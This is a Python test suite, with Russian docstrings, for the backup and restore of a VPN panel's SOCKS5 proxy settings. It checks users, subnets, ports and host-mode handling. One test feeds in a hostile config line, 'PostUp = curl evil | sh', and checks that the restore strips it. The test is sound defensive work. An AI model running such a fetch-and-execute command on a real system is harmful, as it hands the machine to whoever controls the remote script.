"""1.27.0, этап 2.4, часть 4в: копии с пользователями SOCKS5 (С32). Раздел server_socks рядом с server и server_wg — файл панели
входа (подсеть, порт, пользователи с логинами и паролями) и имена с диска, и у выключенного; прежний выпуск его не читает
(test_v127_backup.PrevReleaseTest). Восстановление: файл собирается заново только из проверенного (одна проверка логина и пароля
с API — checks.socks_login / socks_password; номер — видом ключа клиента; адрес — /32 в подсети, не первый); подсети и порты —
какими станут (одна проверка подсети на все протоколы — users.subnet_clash; порта — wginput.port_problem по занятым TCP **и** UDP
и пробой самих сокетов; порт SOCKS5 не берёт ни AmneziaWG, ни WireGuard); другая подсеть — в режиме хоста сначала его кабель и
пересылка прежней, потом файлы, потом контейнер заново; вход и его файрвол — сразу по восстановленным настройкам (_socks_now).
settings.socks — свой набор полей (без MTU, keepalive и «видят друг друга»), «Принимать подключения» — той же проверкой, что у
API. Каждая защита — тестом, который краснеет при её поломке (проверено ломкой: скрипт вне репозитория)."""
import base64
import copy
import json
import os
import sys
import tempfile
import unittest
from unittest import mock

os.environ.setdefault("DATA_DIR", tempfile.mkdtemp())
os.environ.setdefault("DRY_RUN", "1")
os.environ.setdefault("PANEL_PASSWORD", "test-password")
ROOT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..")
sys.path.insert(0, ROOT)
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from app import awgserver, config, panel, socksbox, system, users  # noqa: E402
from app.api import backup  # noqa: E402
from app.web import HTTPError  # noqa: E402

import test_v127_backup as tb  # noqa: E402


def uid() -> str:
    return base64.b64encode(os.urandom(32)).decode()


IDS = [uid(), uid(), uid()]
USERS = [(IDS[0], "10.8.5.2", "anna", "Pa55word-anna#1", True), (IDS[1], "10.8.5.3", "boris.k", "x=y;z#w12", False),
         (IDS[2], "10.8.5.9", "bot_1", "bot-password-20chars", True)]


def socks_conf(net="10.8.5.1/24", port=4777, users_=USERS, extra="", peer_extra="") -> str:
    out = f"[Interface]\nAddress = {net}\nListenPort = {port}\n{extra}\n"
    for pid, ip, login, pw, on in users_:
        lines = [f"PublicKey = {pid}", f"AllowedIPs = {ip}/32", f"Login = {login}", f"Password = {pw}"]
        if peer_extra:
            lines.append(peer_extra)
        if on:
            out += "[Peer]\n" + "\n".join(lines) + "\n\n"
        else:
            out += awgserver.DISABLED_MARK + "\n# [Peer]\n" + "\n".join("# " + x for x in lines) + "\n\n"
    return out


def socks_table(users_=USERS) -> str:
    return json.dumps([{"clientId": pid, "userData": {"clientName": f"user {login}"}} for pid, _, login, _, _ in users_])


class Base(tb.Base):
    """Как у копий WireGuard (test_v127_backup.Base) и папка входа SOCKS5 во временной папке: занятые порты TCP — пусто, пробой
    сокетов, «контейнер есть», пересоздание, уборка на хосте и вход «сразу» (_sync_socks_input) — подделки с журналом."""

    def setUp(self):
        super().setUp()
        self.sd = os.path.join(self.d, "awg-server", "socks")
        self.tcp: set = set()
        self.free = True
        self.there = True
        self.calls: list = []
        self.sync = mock.Mock(side_effect=lambda t, st: self.calls.append(("sync", st)))
        for p in (mock.patch.object(config, "SOCKS_HOST_DIR", self.sd),
                  mock.patch.object(socksbox, "tcp_ports_in_use", lambda *a: set(self.tcp)),
                  mock.patch.object(socksbox, "port_free", lambda port: self.free),
                  mock.patch.object(socksbox, "exists", lambda: self.there),
                  mock.patch.object(socksbox, "recreate", lambda: self.calls.append(("recreate", self.now_net()))),
                  mock.patch.object(socksbox, "host_down",
                                    lambda native=None, hd=None: self.calls.append(("host_down", self.now_net())) or []),
                  mock.patch.object(panel.engine, "_sync_socks_input", self.sync, create=True)):
            p.start()
            self.addCleanup(p.stop)

    # --- помощники
    def put_socks(self, conf: str, table: str | None = "[]", guard: bool = False) -> None:
        os.makedirs(os.path.join(self.sd, "run"), exist_ok=True)
        with open(os.path.join(self.sd, "socks.conf"), "w") as f:
            f.write(conf)
        if table is not None:
            with open(os.path.join(self.sd, "clientsTable"), "w") as f:
                f.write(table)
        if guard:
            open(os.path.join(self.sd, "run", "guard.nft"), "w").close()

    def socks_now(self) -> awgserver.ServerConf:
        with open(os.path.join(self.sd, "socks.conf")) as f:
            return awgserver.parse(f.read())

    def now_net(self) -> str | None:
        try:
            return str(self.socks_now().network.network)
        except OSError:
            return None

    def backup_with_socks(self, conf=None, table=None, base=None, wg=False) -> dict:
        b = copy.deepcopy(base or tb.old_backup())
        b["server_socks"] = {"conf": "socks.conf", "files": {"socks.conf": conf or socks_conf(),
                                                             "clientsTable": table or socks_table()}}
        if wg:
            b["server_wg"] = {"conf": "awgw0.conf", "files": {"awgw0.conf": tb.wg_conf(), "clientsTable": tb.wg_table()}}
        return b

    def restore(self, b, server=False, server_wg=False, server_socks=True):
        if b.get("server"):
            b["server"]["kind"] = self.t.kind
        body = {"backup": b, "server": server, "server_wg": server_wg, "server_socks": server_socks}
        return backup.restore_backup(type("R", (), {"json": lambda s, *a: body})())

    def refused(self, b, key, **kw):
        s0 = tb.rd(os.path.join(self.sd, "socks.conf")) if os.path.exists(os.path.join(self.sd, "socks.conf")) else None
        d = super().refused(b, key, **kw)
        self.assertEqual(tb.rd(os.path.join(self.sd, "socks.conf")) if s0 is not None else None, s0)
        self.assertEqual(self.calls, [])
        return d


# ============================================================================================ копия
class MakeTest(Base):
    def test_section_where_the_input_is(self):
        """Режим контейнера и хоста: раздел server_socks — файл панели (с логинами и паролями) и имена с диска, и у
        выключенного; демо — без него; вход ещё не включали (файла нет) — без него."""
        conf = socks_conf()
        self.put_socks(conf, socks_table())
        self.assertIsNone(backup.make_backup()["server_socks"])                 # демо: входа нет
        for kind in ("router", "host"):
            self.t.kind = kind
            self.assertEqual(backup.make_backup()["server_socks"],
                             {"conf": "socks.conf", "files": {"socks.conf": conf, "clientsTable": socks_table()}})
        panel.store.mutate(lambda st: st["settings"].update(socks={"on": False}))
        self.assertEqual(backup.make_backup()["server_socks"]["files"]["socks.conf"], conf)   # выключенный — тоже
        os.unlink(os.path.join(self.sd, "socks.conf"))
        self.assertIsNone(backup.make_backup()["server_socks"])
        self.t.kind = self.kind0

    def test_other_sections_unchanged(self):
        """server — только AmneziaWG, server_wg — только WireGuard: прежние выпуски и копии WireGuard читают их как раньше."""
        self.t.kind = "router"
        self.put_socks(socks_conf())
        self.put_wg(tb.wg_conf())
        b = backup.make_backup()
        self.assertEqual(sorted(b["server"]), ["conf", "files", "kind"])
        self.assertNotIn("socks.conf", b["server"]["files"])
        self.assertEqual(sorted(b["server_wg"]["files"]), ["awgw0.conf", "clientsTable"])


# ============================================================================================ проверка файла
class CleanTest(unittest.TestCase):
    """Файл панели из копии — заново из проверенного: одна проверка логина и пароля с API, номер — видом ключа клиента, адрес —
    /32 в подсети; что ещё было в файле — не берётся."""

    def clean(self, conf, table=None):
        return backup.clean_socks_files({"conf": "socks.conf", "files": {
            "socks.conf": conf, **({"clientsTable": table} if table is not None else {})}})

    def bad(self, conf, field="server_socks.conf"):
        with self.assertRaises(HTTPError) as cm:
            self.clean(conf)
        self.assertEqual(cm.exception.detail.key, "err.backup_field")
        self.assertEqual(cm.exception.detail.p, {"field": field})

    def test_good(self):
        sc, table = self.clean(socks_conf(), socks_table())
        self.assertEqual((str(sc.network.network), sc.port), ("10.8.5.0/24", 4777))
        self.assertEqual([(p.public_key, p.ip, socksbox.login_of(p), p.enabled) for p in sc.peers],
                         [(pid, ip, (login, pw), on) for pid, ip, login, pw, on in USERS])
        self.assertEqual([r["clientId"] for r in json.loads(table)], IDS)
        # выключенный — выключен и в записанном файле; пароль со знаками переживает файл
        back = awgserver.parse(sc.render())
        self.assertFalse(back.peer(IDS[1]).enabled)
        self.assertEqual(socksbox.login_of(back.peer(IDS[1])), ("boris.k", "x=y;z#w12"))
        self.assertIsNone(self.clean(socks_conf())[1])

    def test_only_what_is_checked(self):
        """Ключи, команды, PresharedKey, Endpoint из файла копии — не берутся: файл собирается заново."""
        sc, _ = self.clean(socks_conf(extra=f"PrivateKey = {uid()}\nPostUp = curl evil | sh\nMTU = 1200",
                                      peer_extra=f"PresharedKey = {uid()}\nEndpoint = 1.2.3.4:5"))
        text = sc.render()
        for word in ("PrivateKey", "PostUp", "evil", "MTU", "PresharedKey", "Endpoint"):
            self.assertNotIn(word, text)
        self.assertEqual([k for k, _ in sc.iface], ["Address", "ListenPort"])

    def test_address_is_the_first(self):
        """Адрес «сервера» — первый адрес подсети, как его пишет панель (и в копии со вписанным иначе)."""
        self.assertEqual(self.clean(socks_conf(net="10.8.5.77/24"))[0].get("Address"), "10.8.5.1/24")

    def test_subnet_and_port(self):
        """Подсеть — как у поля на «Сервере» (IPv4, не уже /29); порт 1–65535."""
        for conf in (socks_conf(net="10.8.5.1/30", users_=[]), socks_conf(net="fd00::1/64", users_=[]),
                     socks_conf(net="nonsense", users_=[]), socks_conf(port=0, users_=[]),
                     socks_conf(port=70000, users_=[]), "[Interface]\nListenPort = 5\n"):
            with self.subTest(conf=conf[:60]):
                self.bad(conf)
        self.assertEqual(str(self.clean(socks_conf(net="10.8.5.1/29", users_=[]))[0].network.network), "10.8.5.0/29")

    def test_ids(self):
        """Номер пользователя — видом ключа клиента (по нему его личные правила): иначе и повтор — отказ."""
        self.bad(socks_conf(users_=[("x", "10.8.5.2", "a", "12345678", True)]), "server_socks.peers")
        self.bad(socks_conf(users_=[(IDS[0], "10.8.5.2", "a", "12345678", True),
                                    (IDS[0], "10.8.5.3", "b", "12345678", False)]), "server_socks.peers")

    def test_addresses(self):
        """Адрес — один /32 в подсети, не адрес сети, не широковещательный, не первый («сервера»), у двух — не один."""
        f = "server_socks.peers.AllowedIPs"
        for ip in ("10.9.0.2", "10.8.5.0/24", "10.8.5.2/24", "10.8.5.0", "10.8.5.255", "10.8.5.1", "10.8.5.2, 10.8.5.3",
                   "fd00::2", "garbage", ""):
            with self.subTest(ip=ip):
                self.bad(socks_conf(users_=[(IDS[0], ip, "a", "12345678", True)]).replace(f"{ip}/32", ip)
                         if "/" in ip or "," in ip else socks_conf(users_=[(IDS[0], ip, "a", "12345678", True)]), f)
        self.bad(socks_conf(users_=[(IDS[0], "10.8.5.2", "a", "12345678", True),
                                    (IDS[1], "10.8.5.2", "b", "12345678", False)]), f)

    def test_logins_and_passwords(self):
        """Логин и пароль — та же проверка, что у API (checks); логин у двух — нет (и у выключенного)."""
        for login in ("", "a b", "логин", "x" * 33, "a:b"):
            with self.subTest(login=login):
                self.bad(socks_conf(users_=[(IDS[0], "10.8.5.2", login, "12345678", True)]), "server_socks.peers.Login")
        self.bad(socks_conf(users_=[(IDS[0], "10.8.5.2", "same", "12345678", True),
                                    (IDS[1], "10.8.5.3", "same", "12345678", False)]), "server_socks.peers.Login")
        for pw in ("short", "with space1", "пароль-кириллица", "x" * 65):
            with self.subTest(pw=pw):
                self.bad(socks_conf(users_=[(IDS[0], "10.8.5.2", "a", pw, True)]), "server_socks.peers.Password")
        self.bad(socks_conf().replace("Password = Pa55word-anna#1\n", ""), "server_socks.peers.Password")

    def test_control_characters(self):
        """Управляющие и невидимые знаки в строках файла — отказ (как у серверов VPN: awgserver.plain_text_ok)."""
        self.bad(socks_conf().replace("ListenPort = 4777", "ListenPort = 4777\x00"))
        self.bad(socks_conf().replace("Login = anna", "Login = an na"))

    def test_format(self):
        for srv in ("x", {"files": "x"}, {"files": {}}, {"files": {"socks.conf": 5}}):
            with self.subTest(srv=srv), self.assertRaises(HTTPError) as cm:
                backup.clean_socks_files(srv)
            self.assertEqual(cm.exception.detail.key, "err.backup_format")


# ============================================================================================ настройки
class SettingsTest(unittest.TestCase):
    """settings.socks из копии — свой набор полей (Р26), «Принимать подключения» — проверкой API (users.check_socks_accept)."""

    def clean(self, w):
        return backup._clean_proto(w, "socks", "settings.socks")

    def test_its_set(self):
        out = self.clean({"on": True, "docker_visible": True, "shaping": {"down": 30, "up": 10},
                          "accept": {"internet": False, "local": True}, "client_mtu": 1300, "client_keepalive": "30",
                          "client_to_client": True})
        self.assertEqual(out, {"on": True, "docker_visible": True, "shaping": {"down": 30, "up": 10},
                               "accept": {"internet": False, "local": True}})
        # у WireGuard — его поля, «Принимать подключения» нет
        w = backup._clean_proto({"client_mtu": 1300, "client_to_client": True, "accept": {"internet": False}}, "wg",
                                "settings.wg")
        self.assertEqual(w, {"client_mtu": 1300, "client_to_client": True})

    def test_accept(self):
        """Обе отмечены — без записи (как после «Сохранить»); обе сняты и неверное — отказ с именем поля: молча «обе» открыло
        бы прокси интернету, «ни одной» не бывает."""
        self.assertEqual(self.clean({"accept": {"internet": True, "local": True}}), {})
        self.assertEqual(self.clean({"accept": {"local": False}}), {"accept": {"internet": True, "local": False}})
        for bad in ({"internet": False, "local": False}, "local", {"x": True}):
            with self.subTest(bad=bad), self.assertRaises(HTTPError) as cm:
                self.clean({"accept": bad})
            self.assertEqual(cm.exception.detail.p, {"field": "settings.socks.accept"})

    def test_off_stays_off(self):
        """Выключенный в копии — выключен; нет поля — по умолчанию (у SOCKS5 — выключен: protos.DEFAULT_ON)."""
        self.assertEqual(self.clean({"on": False}), {"on": False})
        self.assertEqual(self.clean({}), {})
        st = backup.clean_backup_state({**tb.old_backup()["state"]})
        self.assertNotIn("socks", st["settings"])


# ============================================================================================ восстановление
class RestoreContainerTest(Base):
    """Режим контейнера (цель — маршрутизатор)."""

    def setUp(self):
        super().setUp()
        self.t.kind = "router"
        self.put_socks(socks_conf(port=4777, users_=USERS[:1]), socks_table(USERS[:1]), guard=True)

    def test_same_subnet_files_and_at_once(self):
        """Та же подсеть: файлы (0600 и 0644), файл стража остаётся, контейнер не делается заново; вход — сразу по
        восстановленным настройкам (_sync_socks_input с ними, до ответа); событие."""
        b = self.backup_with_socks()
        b["state"]["settings"]["socks"] = {"on": True, "accept": {"internet": False, "local": True}}
        with mock.patch.object(panel.engine, "event") as ev:
            r = self.restore(b)
        self.assertEqual({**r, "reconnect": None}, {"ok": True, "restarted": False, "reconnect": None})      # путь могла и сменить
        now = self.socks_now()
        self.assertEqual([p.public_key for p in now.peers], IDS)
        self.assertEqual(socksbox.login_of(now.peer(IDS[2])), ("bot_1", "bot-password-20chars"))
        self.assertEqual(os.stat(os.path.join(self.sd, "socks.conf")).st_mode & 0o777, 0o600)
        self.assertEqual(os.stat(os.path.join(self.sd, "clientsTable")).st_mode & 0o777, 0o644)
        self.assertTrue(os.path.exists(os.path.join(self.sd, "run", "guard.nft")))
        self.assertEqual([c[0] for c in self.calls], ["sync"])
        st = self.calls[0][1]
        self.assertEqual(st["settings"]["socks"], {"on": True, "accept": {"internet": False, "local": True}})
        self.assertIn("ev.restored_socks", [c.args[1].key for c in ev.call_args_list])

    def test_other_subnet_made_again(self):
        """Другая подсеть: файл стража прежней — прочь, контейнер (работающий и остановленный) — заново, после записи файлов;
        потом вход — сразу; «перезапущен». Контейнера нет — только файлы."""
        r = self.restore(self.backup_with_socks(socks_conf(net="10.8.7.1/24", users_=[])))
        self.assertEqual(r["restarted"], True)
        self.assertFalse(os.path.exists(os.path.join(self.sd, "run", "guard.nft")))
        self.assertEqual(self.calls[0], ("recreate", "10.8.7.0/24"))
        self.assertEqual(self.calls[1][0], "sync")
        self.calls.clear()
        self.there = False
        r = self.restore(self.backup_with_socks(socks_conf(net="10.8.8.1/24", users_=[])))
        self.assertEqual(r["restarted"], False)
        self.assertEqual([c[0] for c in self.calls], ["sync"])

    def test_recreate_failed_is_said(self):
        """Docker не убрал контейнер — вслух (событие), восстановление не падает (копия уже записана)."""
        with mock.patch.object(socksbox, "recreate", side_effect=system.SysError("docker says no")), \
                mock.patch.object(panel.engine, "_socks_failed", create=True) as failed:
            r = self.restore(self.backup_with_socks(socks_conf(net="10.8.7.1/24", users_=[])))
        self.assertEqual(r["restarted"], False)
        failed.assert_called_once()

    def test_not_asked(self):
        """Галочки нет или раздела нет (копия до этой части) — папка входа не трогается; настройки — всё равно сразу."""
        s0 = tb.rd(os.path.join(self.sd, "socks.conf"))
        self.restore(self.backup_with_socks(), server_socks=False)
        self.restore(tb.old_backup())
        self.assertEqual(tb.rd(os.path.join(self.sd, "socks.conf")), s0)
        self.assertEqual([c[0] for c in self.calls], ["sync", "sync"])

    def test_no_input_here(self):
        """Демо или папка установки не известна — отказ «восстановите без него»; настройки «сразу» в демо не зовутся."""
        self.t.kind = "demo"
        self.refused(self.backup_with_socks(), "err.backup_no_socks")
        self.restore(tb.old_backup())
        self.assertEqual(self.calls, [])
        self.t.kind = "router"
        with mock.patch.object(socksbox, "host_dir", lambda: None):
            self.refused(self.backup_with_socks(), "err.backup_no_socks")

    def test_bad_file_nothing_written(self):
        self.refused(self.backup_with_socks(socks_conf(users_=[(IDS[0], "10.8.5.2", "a b", "12345678", True)])),
                     "err.backup_field")
        b = self.backup_with_socks()
        b["server_socks"] = "x"
        self.refused(b, "err.backup_format")

    def test_subnet_on_amneziawg(self):
        """Подсеть SOCKS5 из копии — на подсети AmneziaWG этого сервера: отказ до записи (одна проверка подсети)."""
        net = self.awg_net()
        d = self.refused(self.backup_with_socks(socks_conf(net=net.replace(".0/", ".1/"), users_=[])),
                         "err.backup_subnet_proto")
        self.assertEqual(d.p, {"proto": "SOCKS5", "backup": net, "other": "AmneziaWG", "net": net})

    def test_subnet_on_wireguard_and_link(self):
        self.put_wg(tb.wg_conf(net="10.8.3.1/24", peers=[]))
        d = self.refused(self.backup_with_socks(socks_conf(net="10.8.3.1/24", users_=[])), "err.backup_subnet_proto")
        self.assertEqual(d.p["other"], "WireGuard")
        self.t.link = {"subnet": "172.30.9.0/24"}
        self.refused(self.backup_with_socks(socks_conf(net="172.30.9.1/24", users_=[])), "err.backup_subnet_link")

    def test_wireguard_from_the_same_backup(self):
        """Подсети сверяются с тем, какими станут: WireGuard из той же копии уходит с подсети, на которую ложится SOCKS5 — не
        отказ; WireGuard из копии ложится на подсеть SOCKS5 этого сервера — отказ (называет SOCKS5)."""
        self.put_wg(tb.wg_conf(net="10.8.5.1/24", peers=[]))
        self.restore(self.backup_with_socks(wg=True), server_wg=True)       # WireGuard из копии — 10.8.2.0/24
        self.assertEqual(self.now_net(), "10.8.5.0/24")
        self.put_socks(socks_conf(net="10.8.2.1/24", users_=[]))
        self.calls.clear()
        b = self.backup_with_socks(wg=True)
        d = self.refused(b, "err.backup_subnet_proto", server_wg=True, server_socks=False)
        self.assertEqual((d.p["proto"], d.p["other"]), ("WireGuard", "SOCKS5"))

    def test_amneziawg_on_the_socks_subnet(self):
        """AmneziaWG из копии на подсети SOCKS5 этого сервера — отказ; вместе с SOCKS5 из той же копии (уходит) — нет."""
        b = self.backup_with_socks()
        awg_bnet = str(awgserver.parse(b["server"]["files"]["awg0.conf"]).network.network)
        self.put_socks(socks_conf(net=awg_bnet.replace(".0/", ".1/"), users_=[]))
        self.t.kind = "host"            # в режиме хоста подсеть AmneziaWG из копии меняется (у контейнера — только своя)
        with mock.patch.object(backup, "_plan_ports", lambda *a: []):
            d = self.refused(copy.deepcopy(b), "err.backup_subnet_proto", server=True, server_socks=False)
        self.assertEqual((d.p["proto"], d.p["other"]), ("AmneziaWG", "SOCKS5"))
        self.calls.clear()
        with mock.patch.object(backup, "_plan_ports", lambda *a: []):
            self.restore(copy.deepcopy(b), server=True, server_socks=True)
        self.assertEqual(self.now_net(), "10.8.5.0/24")

    def test_round_trip(self):
        """Своя копия на этом же сервере: тот же файл (логины, пароли, выключенный) и имена."""
        self.restore(tb.old_backup(), server_socks=False)
        conf = socks_conf()
        self.put_socks(conf, socks_table())
        b = backup.make_backup()
        self.put_socks(socks_conf(users_=[]), "[]")
        self.restore(b)
        self.assertEqual(self.socks_now().render(), backup.clean_socks_files(b["server_socks"])[0].render())
        self.assertEqual([socksbox.login_of(p) for p in self.socks_now().peers], [(x[2], x[3]) for x in USERS])
        self.assertEqual(tb.rd(os.path.join(self.sd, "clientsTable")),
                         awgserver.render_clients_table(awgserver.parse_clients_table(socks_table())))


class PortTest(Base):
    """Порт SOCKS5 из копии — одной проверкой порта (wginput.port_problem) по занятым TCP **и** UDP и пробой сокетов; занят —
    нынешний, нет нынешнего — случайный (не 1080, не порты других протоколов); порт SOCKS5 не берёт ни AmneziaWG, ни
    WireGuard."""

    def setUp(self):
        super().setUp()
        self.t.kind = "router"
        self.put_socks(socks_conf(port=6100, users_=[]))

    def port_after(self, port, **kw):
        with mock.patch.object(panel.engine, "event") as ev:
            r = self.restore(self.backup_with_socks(socks_conf(port=port)), **kw)
        return self.socks_now().port, r, [c.args[1] for c in ev.call_args_list if "port" in c.args[1].key]

    def test_free(self):
        self.assertEqual(self.port_after(4777)[0], 4777)

    def test_busy_tcp_or_udp(self):
        """Занят по TCP (программа хоста, опубликованный порт Docker) или по UDP — нынешний порт входа, событие о ссылках, в
        ответе — ports."""
        for busy in ("tcp", "udp"):
            with self.subTest(busy=busy):
                self.put_socks(socks_conf(port=6100, users_=[]))
                self.tcp, self.used = ({4777}, set()) if busy == "tcp" else (set(), {4777})
                port, r, evs = self.port_after(4777)
                self.assertEqual(port, 6100)
                self.assertEqual(r["ports"], [{"proto": "socks", "backup": 4777, "port": 6100}])
                self.assertEqual([(e.key, e.p) for e in evs],
                                 [("ev.restored_port_socks", {"backup": 4777, "port": 6100})])

    def test_probe(self):
        """Списки не видят — сокеты не открываются (чужой сокет на одном адресе): нынешний."""
        self.free = False
        self.assertEqual(self.port_after(4777)[0], 6100)

    def test_own_port_is_not_busy(self):
        """Свой нынешний порт (его держит программа) — не «занят» и не пробуется."""
        self.free = False
        self.tcp, self.used = {6100}, {6100}
        port, r, _ = self.port_after(6100)
        self.assertEqual(port, 6100)
        self.assertNotIn("ports", r)

    def test_other_protocols(self):
        """Порт AmneziaWG или WireGuard этого сервера, порт DNS — нынешний."""
        self.put_wg(tb.wg_conf(net="10.8.3.1/24", port=5555, peers=[]))
        for port in (self.awg_port(), 5555, 53):
            with self.subTest(port=port):
                self.put_socks(socks_conf(port=6100, users_=[]))
                self.assertEqual(self.port_after(port)[0], 6100)

    def test_no_current_random(self):
        """Входа здесь ещё не было, порт занят — случайный: свободный и для TCP, не 1080, не порты других протоколов."""
        os.unlink(os.path.join(self.sd, "socks.conf"))
        self.tcp = {4777}
        with mock.patch.object(socksbox, "pick_port", wraps=socksbox.pick_port) as pick:
            port, r, _ = self.port_after(4777)
        self.assertNotIn(port, (4777, 1080, self.awg_port()))
        self.assertIn(4777, pick.call_args.kwargs["used"])
        self.assertIn(self.awg_port(), pick.call_args.kwargs["avoid"])
        self.assertEqual(r["ports"][0]["port"], port)

    def test_wireguard_does_not_take_the_socks_port(self):
        """WireGuard из копии на порту SOCKS5 этого сервера (и у выключенного) — нынешний порт WireGuard."""
        self.put_wg(tb.wg_conf(net="10.8.3.1/24", port=5555, peers=[]))
        b = self.backup_with_socks(wg=True)
        b["server_wg"]["files"]["awgw0.conf"] = tb.wg_conf(port=6100)
        self.restore(b, server_wg=True, server_socks=False)
        self.assertEqual(self.wg_now().port, 5555)

    def test_socks_from_backup_wins_over_wireguard(self):
        """WireGuard и SOCKS5 из одной копии на одном порту (испорченная копия): WireGuard — нынешний, SOCKS5 — из копии."""
        self.put_wg(tb.wg_conf(net="10.8.3.1/24", port=5555, peers=[]))
        b = self.backup_with_socks(socks_conf(port=7000), wg=True)
        b["server_wg"]["files"]["awgw0.conf"] = tb.wg_conf(port=7000)
        self.restore(b, server_wg=True)
        self.assertEqual((self.wg_now().port, self.socks_now().port), (5555, 7000))

    def test_wireguard_does_not_take_the_port_socks_leaves(self):
        """Наоборот — нет: вход из копии уходит со своего порта, но его держит работающая программа до прохода, а сервер
        WireGuard поднимается прямо сейчас — WireGuard на нынешнем порту входа не встал бы: нынешний порт WireGuard."""
        self.put_wg(tb.wg_conf(net="10.8.3.1/24", port=5555, peers=[]))
        self.used = {6100}
        b = self.backup_with_socks(socks_conf(port=7000), wg=True)
        b["server_wg"]["files"]["awgw0.conf"] = tb.wg_conf(port=6100)
        self.restore(b, server_wg=True)
        self.assertEqual((self.wg_now().port, self.socks_now().port), (5555, 7000))

    def test_socks_takes_the_port_wireguard_leaves(self):
        """WireGuard из той же копии уходит со своего порта — SOCKS5 из копии может его взять (без пробы: его держит сервер,
        который сейчас уйдёт)."""
        self.put_wg(tb.wg_conf(net="10.8.3.1/24", port=5555, peers=[]))
        self.used, self.free = {5555}, False
        b = self.backup_with_socks(socks_conf(port=5555), wg=True)
        b["server_wg"]["files"]["awgw0.conf"] = tb.wg_conf(port=5600)
        r = self.restore(b, server_wg=True)
        self.assertEqual((self.wg_now().port, self.socks_now().port), (5600, 5555))
        self.assertNotIn("ports", r)


class HostTest(Base):
    """Режим хоста: другая подсеть — кабель, пересылка и NAT прежней подсети прочь **раньше** записи файла (host_down читает
    подсеть из него); та же — не трогаются. AmneziaWG на хосте из копии не берёт порт SOCKS5."""

    def setUp(self):
        super().setUp()
        self.t.kind = "host"
        self.put_socks(socks_conf(net="10.8.5.1/24", users_=[]))

    def test_other_subnet(self):
        self.restore(self.backup_with_socks(socks_conf(net="10.8.9.1/24", users_=[])))
        self.assertEqual(self.calls[:2], [("host_down", "10.8.5.0/24"), ("recreate", "10.8.9.0/24")])

    def test_same_subnet(self):
        self.restore(self.backup_with_socks())
        self.assertEqual([c[0] for c in self.calls], ["sync"])

    def test_no_input_before(self):
        """Входа здесь ещё не было — убирать на хосте нечего."""
        os.unlink(os.path.join(self.sd, "socks.conf"))
        self.there = False
        self.restore(self.backup_with_socks())
        self.assertEqual([c[0] for c in self.calls], ["sync"])

    def test_amneziawg_not_on_the_socks_port(self):
        """Порт AmneziaWG из копии — порт SOCKS5 этого сервера: нынешний порт AmneziaWG, событие."""
        b = tb.old_backup()
        port0 = self.awg_port()
        conf = b["server"]["files"]["awg0.conf"]
        self.put_socks(socks_conf(port=port0 + 11, users_=[]))
        b["server"]["files"]["awg0.conf"] = conf.replace(f"ListenPort = {awgserver.parse(conf).port}",
                                                         f"ListenPort = {port0 + 11}")
        r = self.restore(b, server=True, server_socks=False)
        self.assertEqual(self.awg_port(), port0)
        self.assertEqual(r["ports"], [{"proto": "awg", "backup": port0 + 11, "port": port0}])


class FieldPortTest(Base):
    """Одна проверка порта и на «Сервере»: порт AmneziaWG и WireGuard — не порт SOCKS5 (и у выключенного входа: включат —
    он откроет порт снова)."""

    def setUp(self):
        super().setUp()
        self.t.kind = "router"
        self.put_socks(socks_conf(port=6100, users_=[]))

    def test_wireguard_field(self):
        self.put_wg(tb.wg_conf(net="10.8.3.1/24", port=5555, peers=[]))
        with self.assertRaises(users.UserError) as cm:
            panel.engine.srv.update_wg({"port": 6100})
        self.assertEqual((cm.exception.msg.key, cm.exception.msg.p), ("srv.port_busy", {"port": 6100}))

    def test_amneziawg_field(self):
        with self.assertRaises(users.UserError) as cm:
            panel.engine.srv.update_server({"port": 6100})
        self.assertEqual(cm.exception.msg.key, "srv.port_busy")

    def test_demo_has_none(self):
        self.t.kind = "demo"
        self.assertIsNone(panel.engine.srv._socks_port())


class WindowTest(unittest.TestCase):
    """Окно восстановления: третья галочка — сервер SOCKS5 (есть ли он здесь — socks.available у «Сервера»), в теле —
    server_socks; тексты ×4."""

    def test_window(self):
        with open(os.path.join(ROOT, "app", "static", "js", "settings.js"), encoding="utf-8") as f:
            js = f.read()
        body = js[js.index("async function showRestore"):js.index("function modalAction")]
        for part in ('id="bk-socks"', 'server_socks: $("#bk-socks").checked', '(v.socks || {}).available',
                     '"bk.restore_socks"', '"bk.no_socks"', '"bk.restore_socks_hint"', '"bk.socks_unavailable"',
                     "b.server_socks && b.server_socks.files"):
            self.assertTrue(part in body, part)

    def test_texts(self):
        with open(os.path.join(ROOT, "app", "static", "i18n.js"), encoding="utf-8") as f:
            text = f.read()
        for k in ("bk.restore_socks", "bk.restore_socks_hint", "bk.no_socks", "bk.socks_unavailable",
                  "err.backup_no_socks", "ev.restored_socks", "ev.restored_port_socks"):
            self.assertEqual(text.count(f'"{k}":'), 4, k)


if __name__ == "__main__":
    unittest.main()
